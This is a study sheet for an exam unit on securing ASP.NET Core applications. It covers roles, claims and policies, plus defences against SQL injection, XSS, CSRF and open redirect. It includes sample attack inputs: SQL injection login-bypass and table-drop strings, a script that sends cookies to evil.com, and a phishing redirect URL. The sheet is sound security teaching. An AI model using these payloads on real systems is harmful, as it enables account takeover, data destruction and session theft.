# Unit 8 (Securing applications): must-see short questions

Section B only (about 5 marks, about 13 minutes each). Full answers: [exam answers, Unit 8](../exam-answers/unit-8.md) · long questions: [9-long-questions.md](../9-long-questions.md).

Unit 8 has appeared in **every paper**. Learn **one block** (roles, claims, policies) and **one table** (the four attacks); every question is a slice of those two.

---

## Must-see list

| Rank | Question | Papers | Times asked |
|---|---|---|---|
| 🔴 1 | **Roles, claims, policies** (define, assign, roles vs policies, admin code) | 2079 B4, 2080 B8, 2081 B8, 2082 B12 | **4 years running** |
| 🔴 2 | **SQL injection** (how it occurs, problems, prevention) | 2080 B7, 2079 B5, 2078 B10 (+ long 2078 A2) | 3 |
| 🔴 3 | **Open redirect** | 2081 B11, 2078 B4, 2078 B12 | 3 |
| 🟠 4 | **XSS** and output encoding | 2082 B9 (+ long 2079 A2) | 1 + long |
| 🟠 5 | **CSRF** | 2080 B12 | 1 |
| 🟢 6 | ASP.NET Core Identity setup | Model B12 | model |
| 🟢 7 | *Likely:* authentication vs authorization | inside every roles answer | 0 alone |
| 🟢 8 | *Likely:* common web vulnerabilities (OWASP) | part of 2079 A2 | 0 short |

---

## The four attacks (draw this in any vulnerabilities answer)

| Attack | Cause | Defence in ASP.NET Core |
|---|---|---|
| **SQL injection** | input **concatenated into SQL** | parameters (`@name`), EF Core |
| **XSS** | input **output as HTML without encoding** | Razor `@` encoding; never `Html.Raw` on user input |
| **CSRF** | the browser **sends cookies automatically** cross-site | anti-forgery token, `[ValidateAntiForgeryToken]`, SameSite |
| **Open redirect** | **trusting `returnUrl`** | `Url.IsLocalUrl()`, `LocalRedirect()` |

---

## 1. Roles, claims, policies 🔴 (2079 B4, 2080 B8, 2081 B8, 2082 B12)

**Opening line (every answer):** *authentication = who you are (fails with 401); authorization = what you may do (fails with 403).*

| Term | Definition | Example |
|---|---|---|
| **Role** | a **group** the user belongs to | `Admin`, `Teacher` |
| **Claim** | a **name–value fact** about the user | `Department = HR` |
| **Policy** | a **named rule** built from roles, claims or custom logic | `"HROnly"`: needs `Department = HR` |

**Assign (2079 B4):**
```csharp
await roleManager.CreateAsync(new IdentityRole("Admin"));
await userManager.AddToRoleAsync(user, "Admin");                          // role
await userManager.AddClaimAsync(user, new Claim("Department", "HR"));     // claim
```
**Define policies (Program.cs):**
```csharp
builder.Services.AddAuthorization(options =>
{
    options.AddPolicy("AdminOnly", policy => policy.RequireRole("Admin"));
    options.AddPolicy("HROnly", policy => policy.RequireClaim("Department", "HR"));
});
```
**Use (2082 B12: admin can create, update and delete any article):**
```csharp
[Authorize(Roles = "Admin")]                 // every action in this controller: Admin only
public class ArticleController : Controller
{
    public IActionResult Create() { return View(); }
    public IActionResult Edit(int id) { return View(); }
    public IActionResult Delete(int id) { return View(); }

    [AllowAnonymous]                         // except this one: anyone can read
    public IActionResult Index() { return View(); }
}
[Authorize(Policy = "HROnly")] public IActionResult Salary() { return View(); }
```

**Roles vs policies (2081 B8):**

| Roles | Policies |
|---|---|
| check group membership only | check roles, claims or any custom logic |
| `[Authorize(Roles = "Admin")]` | `[Authorize(Policy = "HROnly")]` |
| role names repeated on many actions | rule defined **once** in `Program.cs` |
| coarse-grained | fine-grained, flexible (e.g. age ≥ 18) |

`[Authorize(Roles = "A,B")]` = A **or** B; two attributes = A **and** B.

---

## 2. SQL injection 🔴 (2080 B7, 2079 B5, 2078 B10)

> *SQL injection is an attack where malicious SQL is typed into an input field and executed by the database because the application builds SQL by concatenating user input.*

**Scenario (login):**
```csharp
string sql = "SELECT * FROM Users WHERE Username = '" + user + "' AND Password = '" + pass + "'";   // ❌
```
Attacker types username `' OR '1'='1' --`:
```sql
SELECT * FROM Users WHERE Username = '' OR '1'='1' --' AND Password = '...'
```
The `'` closes the quote, `'1'='1'` is always true, and `--` comments out the password check, so the login is bypassed. `'; DROP TABLE Users; --` would delete the table.

**Problems that lead to it (2079 B5):** string concatenation, no input validation, a DB account with too many rights, raw DB errors shown to users, dynamic SQL in stored procedures.

**Prevention (2078 B10):**
```csharp
SqlCommand cmd = new SqlCommand("SELECT * FROM Users WHERE Username = @u AND Password = @p", con);
cmd.Parameters.AddWithValue("@u", user);                 // ✅ the value travels as data, never as SQL
cmd.Parameters.AddWithValue("@p", pass);
```
Also: EF Core / LINQ (always parameterised), input validation, least privilege, hide error details, stored procedures with parameters.

---

## 3. Open redirect 🔴 (2081 B11, 2078 B4, 2078 B12)

> *An open redirect is a vulnerability where an app redirects to a URL taken from user input (such as `returnUrl`) without checking it, so attackers can send users from a trusted site to a malicious one, usually for phishing.*

**Steps:** an email link `https://yourcollege.edu/Account/Login?returnUrl=https://yourco11ege.edu/login` → the user logs in on the **real** site → `Redirect(returnUrl)` sends them to the **fake** look-alike → "session expired, log in again" → the attacker gets the password.

```csharp
return Redirect(returnUrl);                              // ❌ any site

if (Url.IsLocalUrl(returnUrl))                           // ✅ only this site
{
    return Redirect(returnUrl);
}
return RedirectToAction("Index", "Home");
// or simply: return LocalRedirect(returnUrl);           // throws if not local
```

---

## 4. XSS and output encoding 🟠 (2082 B9)

> *XSS (cross-site scripting) is an attack where a malicious script is injected into a page and runs in other users' browsers, typically to steal cookies or session data.*

**Case:** a user saves the comment `<script>fetch("https://evil.com?c=" + document.cookie)</script>`; every visitor's browser runs it.

**ASP.NET Core's defence: output encoding.** Razor's `@` converts special characters before output:

| Character | Encoded |
|---|---|
| `<` | `&lt;` |
| `>` | `&gt;` |
| `"` | `&quot;` |
| `'` | `&#x27;` |

```html
<p>@comment.Text</p>              ✅ shown as text, not executed
<p>@Html.Raw(comment.Text)</p>    ❌ encoding turned off: the script runs
```
Also: validate input, `HttpOnly` cookies (JavaScript can't read them), Content Security Policy, `HtmlEncoder` / `JavaScriptEncoder` in C# code.

---

## 5. CSRF 🟠 (2080 B12)

> *CSRF (cross-site request forgery) makes a logged-in user's browser send an unwanted request to a site; the browser attaches the user's cookies automatically, so the request looks genuine.*

**Example:** you're logged in to `bank.com`; `evil.com` has a hidden form that auto-posts to `bank.com/transfer`; your cookie goes with it, so money is transferred.

**Defence: anti-forgery token.** The server puts a secret random token in every form; another site can't know it.
```html
<form asp-action="Transfer" method="post">   <!-- the tag helper adds __RequestVerificationToken automatically -->
```
```csharp
[HttpPost]
[ValidateAntiForgeryToken]                    // rejects the request if the token is missing or wrong
public IActionResult Transfer(TransferModel m) { ... }
```
Also: `SameSite` cookies; never change data on GET. Laravel equivalent: `@csrf`.

---

## 6. ASP.NET Core Identity (Model B12) 🟢

> *Identity is ASP.NET Core's membership system: users, password hashing, login/logout, roles and claims, stored in a database through EF Core.*

```csharp
builder.Services.AddDbContext<AppDbContext>(o => o.UseSqlServer(cs));
builder.Services.AddIdentity<IdentityUser, IdentityRole>()
       .AddEntityFrameworkStores<AppDbContext>();
app.UseAuthentication();
app.UseAuthorization();
```
Services: `UserManager` (create users, add roles and claims), `SignInManager` (`PasswordSignInAsync`, `SignOutAsync`), `RoleManager` (create roles). The context inherits `IdentityDbContext`; run migrations to create the tables.

---

## 7. Likely: common web vulnerabilities 🟢

Injection (SQL) · XSS · CSRF · open redirect · broken authentication (weak passwords, no lockout) · sensitive data exposure (no HTTPS; fix with `UseHttpsRedirection` + `UseHsts`) · security misconfiguration (detailed errors in production) · insecure direct object reference (`/Order/5` belonging to someone else). For each: one-line cause plus one-line fix.

---

## 60-second card

- **AuthN** = who you are (401) · **AuthZ** = what you may do (403)
- **Role** = group · **Claim** = fact · **Policy** = named rule (`AddPolicy` in Program.cs)
- `[Authorize]`, `[Authorize(Roles = "Admin")]`, `[Authorize(Policy = "HROnly")]`, `[AllowAnonymous]`
- **SQLi:** `' OR '1'='1' --` → fix with **parameters**
- **XSS:** `@` encodes `<` → `&lt;`; never `Html.Raw` on user input
- **CSRF:** anti-forgery token + `[ValidateAntiForgeryToken]`
- **Open redirect:** `Url.IsLocalUrl` / `LocalRedirect`
